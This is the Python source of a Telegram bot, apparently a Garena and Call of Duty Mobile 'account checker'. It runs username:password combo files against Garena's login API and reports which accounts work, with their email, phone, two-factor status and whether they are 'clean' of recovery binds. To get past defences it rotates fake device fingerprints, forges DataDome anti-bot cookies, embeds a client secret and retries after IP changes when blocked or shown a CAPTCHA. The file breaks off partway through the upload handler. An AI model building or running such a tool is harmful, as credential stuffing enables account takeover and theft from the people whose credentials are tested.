#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
Garena Account Checker Telegram Bot
with Auto IP Change Detection and CODM Integration
Compatible with python-telegram-bot v20+
"""

import os
import sys
import re
import time
import json
import uuid
import base64
import hashlib
import random
import logging
import urllib.parse
import shutil
import threading
from datetime import datetime
from typing import Tuple, Dict, Any, Optional, List

import requests
from Crypto.Cipher import AES

# Updated imports for newer version of python-telegram-bot
from telegram import Update
from telegram.constants import ParseMode
from telegram.ext import (
    Application, CommandHandler, MessageHandler, 
    filters, CallbackContext, ConversationHandler
)

# ==================== CONFIGURATION ====================

# Instead of hardcoding, use environment variables:
TELEGRAM_BOT_TOKEN = os.environ.get("BOT_TOKEN")  # Replace with your bot token

# Add your Telegram user ID(s) here - leave empty to allow all users
AUTHORIZED_USER_IDS = [6637067482]  # Example: [123456789, 987654321]

# ==================== LOGGING SETUP ====================

logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# Suppress noisy loggers
logging.getLogger("urllib3").setLevel(logging.WARNING)
logging.getLogger("requests").setLevel(logging.WARNING)
logging.getLogger("httpx").setLevel(logging.WARNING)

# ==================== CONSTANTS ====================

UPLOAD_FILE = 0
MAX_RETRY_ATTEMPTS = 3
IP_CHECK_INTERVAL = 5  # seconds
MAX_IP_WAIT_TIME = 300  # 5 minutes
ACCOUNT_CHECK_DELAY = 1  # seconds between checks

# Android devices for rotation
_ANDROID_DEVICES = [
    ("SM-S928B", "AP3A.241005.015"), ("SM-S926B", "AP2A.240905.003"),
    ("SM-S918B", "UP1A.231005.007"), ("SM-S911B", "UP1A.231005.007"),
    ("SM-S906B", "SP1A.210812.016"), ("SM-S901B", "SP1A.210812.016"),
    ("SM-G991B", "UP1A.231005.007"), ("SM-A546B", "UP1A.231005.007"),
    ("SM-A156B", "AP2A.240805.005"), ("SM-A536B", "SP1A.210812.016"),
    ("SM-A346B", "TP1A.220624.014"), ("SM-A245F", "TP1A.220624.014"),
    ("Pixel 9 Pro", "AP4A.250205.002"), ("Pixel 8", "AP2A.240905.003"),
    ("Pixel 7a", "UP1A.231005.007"), ("Pixel 7", "TQ3A.230901.001"),
    ("Pixel 6a", "TP1A.220905.004"), ("Pixel 5", "RD1A.200810.022"),
    ("23127PN0CG", "AP2A.240905.003"), ("23049PCD8G", "UKQ1.230804.001"),
    ("2312DRA50G", "UKQ1.230804.001"), ("23021RAAEG", "AQ3A.240829.003"),
    ("2201116SG", "UP1A.231005.007"), ("22041219PG", "AP1A.240505.005"),
    ("22021211RG", "TP1A.220624.014"), ("2211133G", "UP1A.231005.007"),
    ("CPH2609", "TP1A.220624.014"), ("CPH2591", "AP2A.240805.005"),
    ("CPH2551", "TP1A.220624.014"), ("CPH2385", "SP1A.210812.016"),
    ("V2307", "TP1A.220624.014"), ("V2254A", "UP1A.231005.007"),
    ("RMX3771", "AP1A.240405.002"), ("RMX3686", "TP1A.220624.014"),
    ("LE2125", "AP1A.240505.005"), ("LE2115", "SP1A.210812.016"),
    ("POCO X5 Pro", "TKQ1.221114.001"), ("POCO F4", "TKQ1.221114.001"),
    ("moto g84 5G", "UKQ1.230917.001"), ("moto g72", "T2RLS33.69-23-6"),
    ("Nokia G60", "TP1A.220624.014"), ("Nokia X30", "TP1A.220624.014"),
]

_CHROME_VERSIONS = [
    "130.0.6723.86", "131.0.6778.104", "132.0.6834.110",
    "133.0.6917.92", "134.0.6998.85", "135.0.7049.100",
    "136.0.7103.60", "137.0.7151.78", "138.0.7204.100",
]

_ANDROID_VERSIONS = [11, 12, 13, 14, 15]
_GARENA_SDK_VERSION = "5.12.1"

# ==================== UTILITY CLASSES ====================

class DeviceManager:
    """Manages device fingerprint rotation to avoid detection."""
    
    def __init__(self):
        self._idx = 0
        self._lock = threading.Lock()
    
    def get_next(self) -> dict:
        """Get next device in rotation."""
        with self._lock:
            device, build = _ANDROID_DEVICES[self._idx % len(_ANDROID_DEVICES)]
            self._idx += 1
        
        chrome = random.choice(_CHROME_VERSIONS)
        android = random.choice(_ANDROID_VERSIONS)
        chrome_major = chrome.split(".")[0]
        
        ua_full = (
            f"Mozilla/5.0 (Linux; Android {android}; {device} "
            f"Build/{build}; wv) AppleWebKit/537.36 "
            f"(KHTML, like Gecko) Version/4.0 "
            f"Chrome/{chrome} Mobile Safari/537.36; "
            f"GarenaMSDK/{_GARENA_SDK_VERSION}({device} ;Android {android};en;us;)"
        )
        
        return {
            "device": device,
            "build": build,
            "android": android,
            "chrome": chrome,
            "chrome_major": chrome_major,
            "device_id": f"02-{uuid.uuid4()}",
            "ua_full": ua_full,
            "ua_short": f"GarenaMSDK/{_GARENA_SDK_VERSION}({device} ;Android {android};en;us;)",
        }
    
    def get_random(self) -> dict:
        """Get random device."""
        device, build = random.choice(_ANDROID_DEVICES)
        chrome = random.choice(_CHROME_VERSIONS)
        android = random.choice(_ANDROID_VERSIONS)
        chrome_major = chrome.split(".")[0]
        
        ua_full = (
            f"Mozilla/5.0 (Linux; Android {android}; {device} "
            f"Build/{build}; wv) AppleWebKit/537.36 "
            f"(KHTML, like Gecko) Version/4.0 "
            f"Chrome/{chrome} Mobile Safari/537.36; "
            f"GarenaMSDK/{_GARENA_SDK_VERSION}({device} ;Android {android};en;us;)"
        )
        
        return {
            "device": device,
            "build": build,
            "android": android,
            "chrome": chrome,
            "chrome_major": chrome_major,
            "device_id": f"02-{uuid.uuid4()}",
            "ua_full": ua_full,
            "ua_short": f"GarenaMSDK/{_GARENA_SDK_VERSION}({device} ;Android {android};en;us;)",
        }


class IPDetector:
    """Handles IP detection and change monitoring with automatic retry."""
    
    def __init__(self):
        self.current_ip = None
        self.lock = threading.Lock()
        self.ip_services = [
            'https://api.ipify.org',
            'https://icanhazip.com',
            'https://ident.me',
            'https://checkip.amazonaws.com',
            'https://ifconfig.me/ip',
            'https://ipecho.net/plain',
        ]
    
    def get_current_ip(self) -> Optional[str]:
        """Get current public IP address."""
        for service in self.ip_services:
            try:
                response = requests.get(service, timeout=10)
                if response.status_code == 200:
                    ip = response.text.strip()
                    # Validate IP format
                    if ip and '.' in ip and len(ip) < 20 and not ip.startswith('<'):
                        with self.lock:
                            self.current_ip = ip
                        return ip
            except Exception:
                continue
        return None
    
    def wait_for_ip_change(
        self, 
        original_ip: Optional[str] = None, 
        check_interval: int = IP_CHECK_INTERVAL,
        max_wait_time: int = MAX_IP_WAIT_TIME,
        callback: Optional[callable] = None
    ) -> bool:
        """
        Wait for IP address to change.
        Returns True if IP changed, False if timeout.
        """
        if original_ip is None:
            original_ip = self.get_current_ip()
        
        if not original_ip:
            logger.warning("Could not determine current IP, using fallback wait")
            time.sleep(30)
            return True
        
        logger.info(f"Waiting for IP change - Current IP: {original_ip}")
        logger.info(f"Check every {check_interval}s, max wait {max_wait_time // 60} minutes")
        
        start_time = time.time()
        check_count = 0
        
        while time.time() - start_time < max_wait_time:
            check_count += 1
            current_ip = self.get_current_ip()
            
            if current_ip and current_ip != original_ip:
                logger.info(f"IP changed successfully! {original_ip} -> {current_ip}")
                if callback:
                    callback(current_ip)
                return True
            
            # Log periodic updates
            if check_count % 12 == 0:  # Every ~60 seconds
                elapsed = int(time.time() - start_time)
                logger.info(f"Still waiting for IP change... ({elapsed}s elapsed)")
            
            time.sleep(check_interval)
        
        logger.warning(f"IP did not change after {max_wait_time} seconds")
        return False
    
    def is_ip_blocked(self, session: Optional[requests.Session] = None) -> bool:
        """Check if current IP might be blocked."""
        test_url = "https://auth.garena.com/api/prelogin?app_id=100082&account=test&format=json"
        try:
            response = requests.get(test_url, timeout=10)
            if response.status_code == 403:
                return True
            if "captcha" in response.text.lower() or "dd" in response.text.lower():
                return True
            return False
        except Exception:
            return True  # Assume blocked on error


class DataDomeManager:
    """Manages DataDome cookies with automatic refresh on block."""
    
    def __init__(self):
        self.current_datadome = None
        self.failed_attempts = 0
        self.lock = threading.Lock()
    
    def get_fresh_datadome(self) -> Optional[str]:
        """Fetch a fresh datadome cookie."""
        url = 'https://dd.garena.com/js/'
        headers = {
            'accept': '*/*',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Safari/537.36',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://account.garena.com',
            'referer': 'https://account.garena.com/'
        }
        
        payload = {
            "jsData": json.dumps({
                "ttst": 76.7, "ifov": False, "hc": 4, "br_oh": 824, "br_ow": 1536,
                "wbd": False, "dp0": True, "tagpu": 5.738, "wdif": False, "wdifrm": False,
                "npmtm": False, "br_h": 738, "br_w": 260, "isf": False, "nddc": 1,
                "rs_h": 864, "rs_w": 1536, "rs_cd": 24, "phe": False, "nm": False,
                "jsf": False, "lg": "en-US", "pr": 1.25, "ars_h": 824, "ars_w": 1536,
                "tz": -480, "str_ss": True, "str_ls": True, "str_idb": True, "str_odb": False,
                "plgod": False, "plg": 5, "plgne": True, "plgre": True, "plgof": False,
                "plggt": False, "pltod": False, "hcovdr": False, "hcovdr2": False,
                "plovdr": False, "plovdr2": False, "ftsovdr": False, "ftsovdr2": False,
                "lb": False, "eva": 33, "lo": False, "ts_mtp": 0, "ts_tec": False,
                "ts_tsa": False, "vnd": "Google Inc.", "bid": "NA", "mmt": "application/pdf,text/pdf",
                "plu": "PDF Viewer,Chrome PDF Viewer,Chromium PDF Viewer,Microsoft Edge PDF Viewer,WebKit built-in PDF",
                "hdn": False, "awe": False, "geb": False, "dat": False, "med": "defined",
                "aco": "probably", "acots": False, "acmp": "probably", "acmpts": True,
                "acw": "probably", "acwts": False, "acma": "maybe", "acmats": False,
                "acaa": "probably", "acaats": True, "ac3": "", "ac3ts": False,
                "acf": "probably", "acfts": False, "acmp4": "maybe", "acmp4ts": False,
                "acmp3": "probably", "acmp3ts": False, "acwm": "maybe", "acwmts": False,
                "ocpt": False, "vco": "", "vcots": False, "vch": "probably", "vchts": True,
                "vcw": "probably", "vcwts": True, "vc3": "maybe", "vc3ts": False,
                "vcmp": "", "vcmpts": False, "vcq": "maybe", "vcqts": False,
                "vc1": "probably", "vc1ts": True, "dvm": 8, "sqt": False,
                "so": "landscape-primary", "bda": False, "wdw": True, "prm": True,
                "tzp": True, "cvs": True, "usb": True, "cap": True, "tbf": False,
                "lgs": True, "tpd": True
            }),
            'eventCounters': '[]',
            'jsType': 'ch',
            'cid': 'KOWn3t9QNk3dJJJEkpZJpspfb2HPZIVs0KSR7RYTscx5iO7o84cw95j40zFFG7mpfbKxmfhAOs~bM8Lr8cHia2JZ3Cq2LAn5k6XAKkONfSSad99Wu36EhKYyODGCZwae',
            'ddk': 'AE3F04AD3F0D3A462481A337485081',
            'Referer': 'https://account.garena.com/',
            'request': '/',
            'responsePage': 'origin',
            'ddv': '4.35.4'
        }
        
        data = '&'.join(f'{k}={urllib.parse.quote(str(v))}' for k, v in payload.items())
        
        try:
            response = requests.post(url, headers=headers, data=data, timeout=20)
            response.raise_for_status()
            response_json = response.json()
            if response_json.get('status') == 200 and 'cookie' in response_json:
                datadome = response_json['cookie'].split(';')[0].split('=')[1]
                with self.lock:
                    self.current_datadome = datadome
                    self.failed_attempts = 0
                return datadome
        except Exception as e:
            logger.error(f"Error fetching datadome cookie: {e}")
            with self.lock:
                self.failed_attempts += 1
        return None
    
    def get_datadome(self) -> Optional[str]:
        """Get current datadome cookie, refresh if needed."""
        with self.lock:
            if self.current_datadome is None or self.failed_attempts >= 3:
                return self.get_fresh_datadome()
            return self.current_datadome
    
    def report_failure(self):
        """Report a failure with current datadome."""
        with self.lock:
            self.failed_attempts += 1
            if self.failed_attempts >= 3:
                self.current_datadome = None


# ==================== CORE CHECKER FUNCTIONS ====================

def get_passmd5(password: str) -> str:
    """Get MD5 hash of password."""
    decoded_password = urllib.parse.unquote(password)
    return hashlib.md5(decoded_password.encode('utf-8')).hexdigest()


def encode_password(plaintext: str, key: str) -> str:
    """Encode password using AES ECB."""
    key_bytes = bytes.fromhex(key)
    plaintext_bytes = bytes.fromhex(plaintext)
    cipher = AES.new(key_bytes, AES.MODE_ECB)
    ciphertext = cipher.encrypt(plaintext_bytes)
    return ciphertext.hex()[:32]


def hash_password(password: str, v1: str, v2: str) -> str:
    """Hash password using Garena's algorithm."""
    passmd5 = get_passmd5(password)
    inner_hash = hashlib.sha256((passmd5 + v1).encode()).hexdigest()
    outer_hash = hashlib.sha256((inner_hash + v2).encode()).hexdigest()
    return encode_password(passmd5, outer_hash)


def prelogin(session: requests.Session, account: str) -> Tuple[Optional[str], Optional[str]]:
    """
    Perform prelogin to get v1 and v2 for password hashing.
    Returns (v1, v2) or (None, None) on failure.
    """
    url = 'https://100082.connect.garena.com/api/prelogin'
    
    try:
        account.encode('latin-1')
    except UnicodeEncodeError:
        return None, None
    
    params = {
        'app_id': '100082',
        'account': account,
        'format': 'json',
        'id': str(int(time.time() * 1000))
    }
    
    dev = DeviceManager().get_next()
    headers = {
        "user-agent": dev["ua_full"],
        "accept": "application/json, text/plain, */*",
        "accept-encoding": "gzip, deflate, br, zstd",
        "accept-language": "en-US,en;q=0.9",
        "connection": "keep-alive",
        "host": "100082.connect.garena.com",
        "sec-ch-ua": f'"Chromium";v="{dev["chrome_major"]}", "Not(A:Brand";v="8", "Android WebView";v="{dev["chrome_major"]}"',
        "sec-ch-ua-mobile": "?1",
        "sec-ch-ua-platform": '"Android"',
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "same-origin",
        "x-requested-with": "com.garena.game.codm",
    }
    
    try:
        response = session.get(url, headers=headers, params=params, timeout=15)
        
        if response.status_code == 403:
            return "IP_BLOCKED", None
        
        response.raise_for_status()
        data = response.json()
        
        if 'error' in data:
            return None, None
        
        v1 = data.get('v1')
        v2 = data.get('v2')
        
        return v1, v2
        
    except Exception as e:
        logger.error(f"Prelogin error: {e}")
        return None, None


def login(session: requests.Session, account: str, password: str, v1: str, v2: str) -> Tuple[Optional[str], Optional[str]]:
    """
    Perform login with hashed password.
    Returns (sso_key, error) or (None, error).
    """
    hashed_password = hash_password(password, v1, v2)
    
    url = 'https://100082.connect.garena.com/api/login'
    params = {
        'app_id': '100082',
        'account': account,
        'password': hashed_password,
        'redirect_uri': 'gop100082://auth/',
        'format': 'json',
        'id': str(int(time.time() * 1000))
    }
    
    dev = DeviceManager().get_next()
    headers = {
        'accept': 'application/json, text/plain, */*',
        'accept-encoding': 'gzip, deflate, br, zstd',
        'accept-language': 'en-US,en;q=0.9',
        'host': '100082.connect.garena.com',
        'sec-ch-ua': f'"Not(A:Brand";v="8", "Chromium";v="{dev["chrome_major"]}", "Android WebView";v="{dev["chrome_major"]}"',
        'sec-ch-ua-mobile': '?1',
        'sec-ch-ua-platform': '"Android"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-origin',
        'x-requested-with': 'com.garena.game.codm',
        'user-agent': dev["ua_full"],
    }
    
    try:
        response = session.get(url, headers=headers, params=params, timeout=15)
        response.raise_for_status()
        
        data = response.json()
        
        if 'error' in data:
            error_msg = data['error']
            if error_msg == 'ACCOUNT DOESNT EXIST' or 'invalid' in error_msg.lower():
                return None, "invalid_credentials"
            elif 'captcha' in error_msg.lower():
                return None, "captcha"
            return None, error_msg
        
        sso_key = response.cookies.get('sso_key')
        return sso_key, None
        
    except Exception as e:
        logger.error(f"Login error: {e}")
        return None, str(e)


def get_account_info(session: requests.Session) -> Tuple[Optional[Dict], Optional[str]]:
    """Get account information from init endpoint."""
    headers = {
        'accept': '*/*',
        'referer': 'https://account.garena.com/',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/129.0.0.0 Safari/537.36'
    }
    
    try:
        response = session.get('https://account.garena.com/api/account/init', headers=headers, timeout=15)
        
        if response.status_code == 403:
            return None, "ip_blocked"
        
        response.raise_for_status()
        account_data = response.json()
        
        if 'error' in account_data:
            return None, account_data.get('error')
        
        return account_data, None
        
    except Exception as e:
        logger.error(f"Error getting account info: {e}")
        return None, str(e)


def get_codm_access_token(session: requests.Session) -> Optional[str]:
    """Get CODM access token."""
    try:
        random_id = str(int(time.time() * 1000))
        
        grant_url = "https://100082.connect.garena.com/oauth/token/grant"
        grant_headers = {
            "User-Agent": "Mozilla/5.0 (Linux; Android 15; Lenovo TB-9707F Build/AP3A.240905.015.A2; wv) AppleWebKit/537.36",
            "Accept": "application/json, text/plain, */*",
            "Content-Type": "application/x-www-form-urlencoded;charset=UTF-8",
        }
        
        grant_data = {
            "client_id": "100082",
            "response_type": "code",
            "redirect_uri": "gop100082://auth/",
            "create_grant": "true",
            "login_scenario": "normal",
            "format": "json",
            "id": random_id,
        }
        
        grant_response = session.post(grant_url, headers=grant_headers, data=grant_data, timeout=15)
        grant_response.raise_for_status()
        grant_json = grant_response.json()
        
        auth_code = grant_json.get("code")
        if not auth_code:
            return None
        
        exchange_url = "https://100082.connect.garena.com/oauth/token/exchange"
        exchange_headers = {
            "User-Agent": "GarenaMSDK/5.12.1(Lenovo TB-9707F ;Android 15;en;us;)",
            "Accept": "application/json, text/plain, */*",
            "Content-Type": "application/x-www-form-urlencoded",
        }
        
        exchange_data = {
            "grant_type": "authorization_code",
            "code": auth_code,
            "device_id": f"02-{uuid.uuid4()}",
            "redirect_uri": "gop100082://auth/",
            "source": "2",
            "client_id": "100082",
            "client_secret": "388066813c7cda8d51c1a70b0f6050b991986326fcfb0cb3bf2287e861cfa415",
        }
        
        exchange_response = session.post(exchange_url, headers=exchange_headers, data=exchange_data, timeout=15)
        exchange_response.raise_for_status()
        exchange_json = exchange_response.json()
        
        return exchange_json.get("access_token")
        
    except Exception as e:
        logger.error(f"Error getting CODM token: {e}")
        return None


def get_codm_user_info(session: requests.Session, token: str) -> Dict:
    """Get CODM user information."""
    try:
        check_login_url = "https://api-delete-request.codm.garena.co.id/oauth/check_login/"
        check_headers = {
            "accept": "application/json, text/plain, */*",
            "codm-delete-token": token,
            "user-agent": "Mozilla/5.0 (Linux; Android 11; RMX2195) AppleWebKit/537.36",
            "x-requested-with": "XMLHttpRequest"
        }
        
        check_response = session.get(check_login_url, headers=check_headers, timeout=15)
        check_data = check_response.json()
        
        user_data = check_data.get("user", {})
        if user_data:
            return {
                "codm_nickname": user_data.get("codm_nickname", "N/A"),
                "codm_level": user_data.get("codm_level", "N/A"),
                "region": user_data.get("region", "N/A"),
                "uid": user_data.get("uid", "N/A"),
            }
        return {}
        
    except Exception as e:
        logger.error(f"Error getting CODM user info: {e}")
        return {}


def parse_account_details(account_data: Dict) -> Dict:
    """Parse account details from API response."""
    user_info = account_data.get('user_info', {})
    
    binds = []
    
    email = user_info.get('email', 'N/A')
    email_verified = bool(user_info.get('email_v', 0))
    if email != 'N/A' and email and '@' in email:
        binds.append('Email')
    
    mobile_no = user_info.get('mobile_no', 'N/A')
    if mobile_no != 'N/A' and mobile_no and mobile_no.strip():
        binds.append('Phone')
    
    if user_info.get('is_fbconnect_enabled', False):
        binds.append('Facebook')
    
    id_card = user_info.get('idcard', 'N/A')
    if id_card != 'N/A' and id_card and id_card.strip():
        binds.append('ID Card')
    
    is_clean = len(binds) == 0 and not email_verified
    
    details = {
        'uid': user_info.get('uid', 'N/A'),
        'username': user_info.get('username', 'N/A'),
        'nickname': user_info.get('nickname', 'N/A'),
        'email': email,
        'email_verified': email_verified,
        'is_clean': is_clean,
        'bind_status': f"Bound ({', '.join(binds)})" if binds else "Clean",
        'personal': {
            'mobile_no': mobile_no,
            'country': user_info.get('acc_country', 'N/A'),
            'id_card': id_card,
        },
        'profile': {
            'shell_balance': user_info.get('shell', 0),
            'avatar': user_info.get('avatar', 'N/A'),
        },
        'security': {
            'two_step_verify': bool(user_info.get('two_step_verify_enable', 0)),
            'authenticator_app': bool(user_info.get('authenticator_enable', 0)),
            'facebook_connected': bool(user_info.get('is_fbconnect_enabled', False)),
        },
        'status': {
            'account_status': "Active" if user_info.get('status', 0) == 1 else "Inactive",
        }
    }
    
    # Get login history
    login_history = account_data.get('login_history', [])
    if login_history and isinstance(login_history, list):
        first_login = login_history[0] if login_history else {}
        details['last_login'] = first_login.get('timestamp', 'Unknown')
        details['last_login_where'] = first_login.get('country', 'N/A')
        details['ip_for_msg'] = first_login.get('ip', 'N/A')
    else:
        details['last_login'] = 'Unknown'
        details['last_login_where'] = 'N/A'
        details['ip_for_msg'] = account_data.get('init_ip', 'N/A')
    
    details['country'] = account_data.get('country', 'N/A')
    
    return details


def check_account_logic(
    username: str, 
    password: str, 
    retry_on_ip_block: bool = True,
    datadome_manager: Optional[DataDomeManager] = None
) -> Tuple[str, str]:
    """
    Core logic for checking a single account.
    Returns (status, message) where status is SUCCESS, FAIL, or IP_BLOCKED.
    """
    if datadome_manager is None:
        datadome_manager = DataDomeManager()
    
    session = requests.Session()
    
    # Get fresh datadome cookie
    datadome = datadome_manager.get_datadome()
    if datadome:
        session.cookies.set('datadome', datadome, domain='.garena.com')
    else:
        return "FAIL", "❌ Failed to get DataDome cookie"
    
    # Prelogin
    v1, v2 = prelogin(session, username)
    
    if v1 == "IP_BLOCKED":
        datadome_manager.report_failure()
        if retry_on_ip_block:
            return "IP_BLOCKED", "🛑 IP Blocked - Auto-detecting IP change..."
        else:
            return "FAIL", "❌ IP Blocked - Please change your IP"
    
    if not v1 or not v2:
        return "FAIL", f"❌ Account '{username}' does not exist"
    
    # Login
    sso_key, error = login(session, username, password, v1, v2)
    
    if not sso_key:
        if error == "invalid_credentials":
            return "FAIL", f"❌ Invalid password for '{username}'"
        elif error == "captcha":
            datadome_manager.report_failure()
            if retry_on_ip_block:
                return "IP_BLOCKED", "🛑 CAPTCHA Required - Auto-detecting IP change..."
            else:
                return "FAIL", "❌ CAPTCHA Required - Please change IP"
        else:
            return "FAIL", f"❌ Login failed: {error}"
    
    # Get account info
    account_data, acc_error = get_account_info(session)
    
    if not account_data:
        if acc_error == "ip_blocked":
            datadome_manager.report_failure()
            if retry_on_ip_block:
                return "IP_BLOCKED", "🛑 IP Blocked - Auto-detecting IP change..."
            else:
                return "FAIL", "❌ IP Blocked during account fetch"
        return "FAIL", f"❌ Failed to get account info: {acc_error}"
    
    # Parse account details
    details = parse_account_details(account_data)
    
    # Check CODM account
    codm_info = None
    has_codm = False
    
    access_token = get_codm_access_token(session)
    if access_token:
        codm_user_info = get_codm_user_info(session, access_token)
        if codm_user_info and codm_user_info.get('codm_nickname') != 'N/A':
            has_codm = True
            codm_info = codm_user_info
    
    # Format result message
    result_message = format_result_message(username, password, details, codm_info, has_codm)
    
    return "SUCCESS", result_message


def format_result_message(
    username: str, 
    password: str, 
    details: Dict, 
    codm_info: Optional[Dict], 
    has_codm: bool
) -> str:
    """Format the result message for Telegram."""
    
    email = details.get('email', 'N/A')
    email_verified = "✓ Verified" if details.get('email_verified') else "✘ Not Verified"
    mobile = details.get('personal', {}).get('mobile_no', 'N/A')
    mobile_bound = "✓ Bound" if mobile != 'N/A' and mobile else "✘ Not Bound"
    shell = details.get('profile', {}).get('shell_balance', 0)
    country = details.get('personal', {}).get('country', 'N/A')
    last_login = details.get('last_login', 'Unknown')
    last_login_where = details.get('last_login_where', 'N/A')
    ipc = details.get('ip_for_msg', 'N/A')
    
    authenticator = "✓ Enabled" if details.get('security', {}).get('authenticator_app') else "✘ Disabled"
    two_step = "✓ Enabled" if details.get('security', {}).get('two_step_verify') else "✘ Disabled"
    
    is_clean = details.get('is_clean', False)
    clean_status = "🧼 CLEAN" if is_clean else "⚠️ NOT CLEAN"
    
    # CODM section
    if has_codm and codm_info:
        codm_section = f"""
--- *Call of Duty: Mobile* ---
🎮 *Nickname:* `{codm_info.get('codm_nickname', 'N/A')}`
📈 *Level:* `{codm_info.get('codm_level', 'N/A')}`
🌐 *Region:* `{codm_info.get('region', 'N/A')}`
🆔 *UID:* `{codm_info.get('uid', 'N/A')}`
"""
    else:
        codm_section = """
--- *Call of Duty: Mobile* ---
⚠️ `No CODM account linked`
"""
    
    mess = f"""
✅ *ACCOUNT FOUND* ✅
`{username}`:`{password}`

--- *Account Details* ---
👤 *Username:* `{username}`
📧 *Email:* `{email}` ({email_verified})
📱 *Mobile:* `{mobile}` ({mobile_bound})
🐚 *Shells:* `{shell}`
🗺️ *Country:* `{country}`

--- *Login Info* ---
🕐 *Last Login:* `{last_login}`
📍 *Location:* `{last_login_where}`
🌐 *IP:* `{ipc}`

--- *Security* ---
🔐 *Authenticator:* {authenticator}
🛡️ *2-Step Auth:* {two_step}
{clean_status}

{codm_section}
"""
    return mess


# ==================== TELEGRAM BOT HANDLERS ====================

async def start(update: Update, context: CallbackContext) -> None:
    """Handle /start command."""
    user_id = update.effective_user.id
    if AUTHORIZED_USER_IDS and user_id not in AUTHORIZED_USER_IDS:
        await update.message.reply_text("⛔️ You are not authorized to use this bot.")
        return

    welcome_message = """
*🤖 GARENA ACCOUNT CHECKER BOT*

*Features:*
• 🔄 Auto-detects IP changes when blocked
• 🎮 Detects CODM accounts with full details
• 🧼 Identifies clean accounts (no binds)
• 📁 Batch checking from text files
• ⚡ Fast and reliable checking

*Commands:*
• `/check <username>:<password>` - Check single account
• `/checkfile` - Start batch scan from file
• `/stop` - Stop current scan

*Auto IP Change Detection:*
When IP gets blocked, the bot will automatically wait and retry once your IP changes. No manual intervention needed!

*Tips to change IP:*
• Toggle Airplane Mode (Mobile Data)
• Use a VPN
• Restart your router
• Change proxy server

*Made with ❤️ by @DARKxStorms*
"""
    await update.message.reply_text(welcome_message, parse_mode=ParseMode.MARKDOWN)


async def check_single_account(update: Update, context: CallbackContext) -> None:
    """Handle /check command for single account."""
    user_id = update.effective_user.id
    if AUTHORIZED_USER_IDS and user_id not in AUTHORIZED_USER_IDS:
        await update.message.reply_text("⛔️ You are not authorized to use this bot.")
        return

    args = context.args
    if not args:
        await update.message.reply_text(
            "Usage: `/check username:password`\n\nExample: `/check myemail@gmail.com:MyPassword123`",
            parse_mode=ParseMode.MARKDOWN
        )
        return

    combo = " ".join(args)
    if ':' not in combo:
        await update.message.reply_text(
            "❌ Invalid format!\n\nUse: `/check username:password`",
            parse_mode=ParseMode.MARKDOWN
        )
        return

    username, password = combo.rsplit(':', 1)
    
    msg = await update.message.reply_text(
        f"🔍 Checking `{username}`...\n⏳ Please wait...",
        parse_mode=ParseMode.MARKDOWN
    )
    
    def check_with_retry():
        datadome_manager = DataDomeManager()
        ip_detector = IPDetector()
        
        status, result_message = check_account_logic(username, password, retry_on_ip_block=True, datadome_manager=datadome_manager)
        
        if status == "IP_BLOCKED":
            # Update message to show we're waiting for IP change
            context.bot.edit_message_text(
                chat_id=update.effective_chat.id,
                message_id=msg.message_id,
                text=f"🔄 `{username}`: {result_message}\n\n⏳ Waiting for IP change...\n💡 Toggle airplane mode or use VPN to change IP faster.\n\nThis will auto-retry when IP changes.",
                parse_mode=ParseMode.MARKDOWN
            )
            
            # Wait for IP change
            original_ip = ip_detector.get_current_ip()
            if ip_detector.wait_for_ip_change(original_ip, check_interval=IP_CHECK_INTERVAL, max_wait_time=MAX_IP_WAIT_TIME):
                # IP changed, retry the check
                context.bot.edit_message_text(
                    chat_id=update.effective_chat.id,
                    message_id=msg.message_id,
                    text=f"🔄 `{username}`: ✅ IP changed! Retrying...",
                    parse_mode=ParseMode.MARKDOWN
                )
                # Retry without IP block detection (to prevent infinite loop)
                status2, result_message2 = check_account_logic(username, password, retry_on_ip_block=False, datadome_manager=datadome_manager)
                context.bot.edit_message_text(
                    chat_id=update.effective_chat.id,
                    message_id=msg.message_id,
                    text=result_message2,
                    parse_mode=ParseMode.MARKDOWN
                )
            else:
                context.bot.edit_message_text(
                    chat_id=update.effective_chat.id,
                    message_id=msg.message_id,
                    text=f"❌ `{username}`: IP did not change after {MAX_IP_WAIT_TIME // 60} minutes.\n\nPlease manually change your IP and try again with `/check {username}:{password}`",
                    parse_mode=ParseMode.MARKDOWN
                )
        else:
            context.bot.edit_message_text(
                chat_id=update.effective_chat.id,
                message_id=msg.message_id,
                text=result_message,
                parse_mode=ParseMode.MARKDOWN
            )
    
    # Run the check in a thread to not block the bot
    threading.Thread(target=check_with_retry, daemon=True).start()


async def check_file_start(update: Update, context: CallbackContext) -> int:
    """Handle /checkfile command - start file upload."""
    user_id = update.effective_user.id
    if AUTHORIZED_USER_IDS and user_id not in AUTHORIZED_USER_IDS:
        await update.message.reply_text("⛔️ You are not authorized to use this bot.")
        return ConversationHandler.END
    
    if context.user_data.get('is_scanning'):
        await update.message.reply_text(
            "⚠️ A file is already being processed.\n\n"
            "Use `/stop` to end the current session first.",
            parse_mode=ParseMode.MARKDOWN
        )
        return ConversationHandler.END

    await update.message.reply_text(
        "📁 *Upload your combo file*\n\n"
        "Please upload a `.txt` file with accounts in format:\n"
        "`username:password`\n\n"
        "*Features:*\n"
        "• Auto IP change detection enabled\n"
        "• Scan will auto-resume when IP changes\n"
        "• Results will be saved and sent when done\n\n"
        "Send `/stop` to cancel.",
        parse_mode=ParseMode.MARKDOWN
    )
    return UPLOAD_FILE


async def handle_file_upload(update: Update, context: CallbackContext) -> int:
    """Handle file upload for batch scanning."""
    chat_id = update.effective_chat.id
    document = update.message.document
    
    if not document.file_name.endswith('.txt'):
        await update.message.reply_text("❌ Please upload a valid `.txt` file.")
        return UPLOAD_FILE

    file = await context.bot.get_file(document.file_id)
    
    # Send initial processing message
    processing_msg = await update.message.reply_text(
        "📥 *Processing file...*\nPlease wait.",
        parse_mode=ParseMode.MARKDOWN
    )
    
    try:
        content = await file.download_as_bytearray()
        content = content.decode('utf-8', errors='ignore')
        accounts = [line.strip() for line in content.splitlines() if ':' in line.strip() and not line.startswith('#')]

        if not accounts:
